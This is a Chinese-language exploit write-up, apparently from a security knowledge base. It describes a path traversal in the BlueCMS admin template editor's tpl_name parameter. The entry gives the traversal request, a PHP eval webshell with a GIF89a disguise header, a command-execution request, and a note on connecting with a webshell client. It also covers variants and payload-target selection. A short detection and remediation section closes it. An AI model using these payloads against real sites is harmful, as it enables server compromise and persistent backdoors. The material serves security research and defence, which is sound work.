---
id: web-php-rce-bluecms-tpl-manage-tpl-name-traversal-write
title: BlueCMS 后台模板编辑 tpl_name 相对路径穿越：加载并覆盖站点根 .php 文件插入 eval 后门
type: scenario
domain: web
path: web/php/rce
technique: bluecms-template-editor-tpl-name-traversal-file-write
tags:
- php
- cms
- bluecms
- path-traversal
- arbitrary-file-write
- backend
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1086
  verified_at: '2026-12-12T19:14:20+08:00'
  notes: 已对照原文全文与61张截图核对；已按原文截图将穿越路径修正为 ../../ann.php 并注明层级按部署调整；保存请求与源码未展示，写回机制为行为推断，维持 medium confidence；未设affected_versions
url: /docs/web/php/rce/web-php-rce-bluecms-tpl-manage-tpl-name-traversal-write/
draft: false
kb_aliases:
- BlueCMS 模板编辑穿越
- tpl_manage.php tpl_name
- ann.php 写马
- 后台模板编辑器任意文件写
- 模板名路径穿越 getshell
---

## 一句话结论

BlueCMS 后台「模板管理 → 编辑模板」接口 `admin/tpl_manage.php?act=edit&tpl_name=<模板名>` 把 `tpl_name` 与模板目录简单拼接后用于读取/保存文件，未做 `realpath` 前缀校验；`tpl_name` 传 `../../ann.php`（模板目录上两级）即可加载站点根目录的 `ann.php` 源码并在保存时覆盖它，将 `<?php @eval($_REQUEST['a']);phpinfo();?>` 插入文件头后访问 `/ann.php?a=system('whoami');` 即以 Web 进程权限执行任意 PHP。

## 原理

- **读取与保存共用可控路径**：模板编辑页根据 `tpl_name` 定位模板文件，把内容读入编辑框；提交保存时又把编辑框内容写回同一路径（原文未展示保存请求字段与源码，写回机制据「编辑框读出根目录源码、访问页面出现注入代码」的行为推断）。代码对 `tpl_name` 只做拼接（如 `模板目录 . '/' . tpl_name`），没有 `realpath` 后校验是否仍位于模板目录。
- **`../` 穿越**：`tpl_name=../../ann.php` 把路径抬出模板目录，落到站点根（原文实测加载出的内容为根目录 `ann.php` 的 PHP 源码：`define('IN_BLUE', true); require_once dirname(__FILE__).'/include/common.inc.php'; ...`），说明该文件先在编辑器中可读，保存即可写。
- **为什么写入后能执行**：`ann.php` 本身就是 Web 可直接访问的 PHP 页面；在文件开头插入 `<?php @eval($_REQUEST['a']);phpinfo();?>` 后，任何请求都会先执行 eval，再继续执行原页面逻辑，业务不受影响，隐蔽性较好。
- **GIF89a 前缀的作用**：实测文件以普通文本 `GIF89a` 开头仍可正常执行——PHP 在 `<?php` 标签外按普通文本输出，标签内代码照常执行。该前缀通常用于让文件内容以图片幻数开头，规避按文件头/内容类型判断的上传或模板保存检测，并不影响 PHP 解析。
- **利用面**：只要能控制 `tpl_name` 指向 Web 根下任意可写 `.php` 文件（如 `../../ann.php`、`../../index.php`），就等价于后台任意 PHP 文件写入；模板目录与站点根的相对层级由部署决定，`../` 的层数按实际调整。

## 触发条件

- 已取得 BlueCMS 后台管理员会话（弱口令、前台 SQL 注入拖库等均可作为入口）。
- 后台模板管理提供编辑/保存功能，且 `tpl_name` 参数可被直接指定为相对路径。
- 目标文件（如 `ann.php`）位于模板目录之外但 Web 进程可写，并可通过 HTTP 访问。
- 保存逻辑不校验文件扩展名、内容类型，也不做路径规范化校验。

## 利用步骤

1. 登录后台，进入「模板管理」，选择任一模板（如 `ann.htm`）进入编辑页，确认请求形如：
   `GET /admin/tpl_manage.php?act=edit&tpl_name=ann.htm HTTP/1.1`
2. 把「模板文件名称」改为相对路径 `../../ann.php`（原文实测值）并加载，编辑框显示站点根 `ann.php` 的源码即穿越成功。
3. 在内容最前面插入后门（`GIF89a` 为可选伪装头，`a` 为连接密码）：
   ```php
   GIF89a
   <?php @eval($_REQUEST['a']);phpinfo();?>
   ```
4. 保存（编辑页提交即可），随后访问：
   ```
   http://target/ann.php?a=system('whoami');
   ```
   页面先输出 `GIF89a`，再执行命令/phpinfo，最后继续渲染原公告页面。
5. 用蚁剑等客户端以 `/ann.php`、密码 `a` 连接，或直接把后门写入其他可访问 `.php` 文件。

## PoC

```http
GET /admin/tpl_manage.php?act=edit&tpl_name=../../ann.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>
```

```text
# 保存的 ann.php 开头内容（示意）
GIF89a
<?php @eval($_REQUEST['a']);phpinfo();?>
<?php
define('IN_BLUE', true);
require_once dirname(__FILE__).'/include/common.inc.php';
...
```

```http
GET /ann.php?a=system('type%20C:\\flag.txt'); HTTP/1.1
Host: target
```

## 变体与关联

- **同类实现**：其他 CMS 的后台模板编辑器（如 lmxcms 模板编辑 `dir` 参数穿越）同样把文件名/目录与模板根拼接后 `file_put_contents`，可用同一“模板名带 `../` 改写 Web 目录 PHP 文件”的思路；区别只在参数名与模板根位置。
- **写入目标选择**：优先选已存在、可访问、内容允许被覆盖的 PHP 页面（公告页、单页），避免覆盖 `index.php` 等入口导致业务异常；也可新建 `.php` 文件（若保存接口允许新文件名）。
- **前缀变体**：`GIF89a` 只是常见幻数伪装，也可用 `GIF89a;`、图片二进制截断后接 `<?php` 等；PHP 均会在标签处开始解析。
- **边界**：`tpl_name` 经过 `basename()`、白名单匹配、`realpath` 前缀校验，或保存时强制 `.htm` 扩展名/模板目录只读时，链断。

## 检测与防御

- **检测**：模板编辑请求的 `tpl_name` 含 `../`、绝对路径或非模板扩展名；模板文件/根目录 PHP 文件出现异常 `GIF89a` 文本头、`eval(`、`$_REQUEST` 等后门特征；模板目录外 `.php` 文件 mtime 异常变化。
- **修复**：对 `tpl_name` 使用 `basename()` 并校验扩展名（仅允许模板后缀）、维护已安装模板文件白名单；保存前用 `realpath()` 确认目标仍在模板目录内，拒绝一切相对路径穿越。
- **加固**：模板目录与站点根 PHP 文件分离权限，Web 进程对模板目录最小写权限；后台模板编辑操作记录审计日志并告警；对上传/保存内容做 PHP 代码特征扫描。
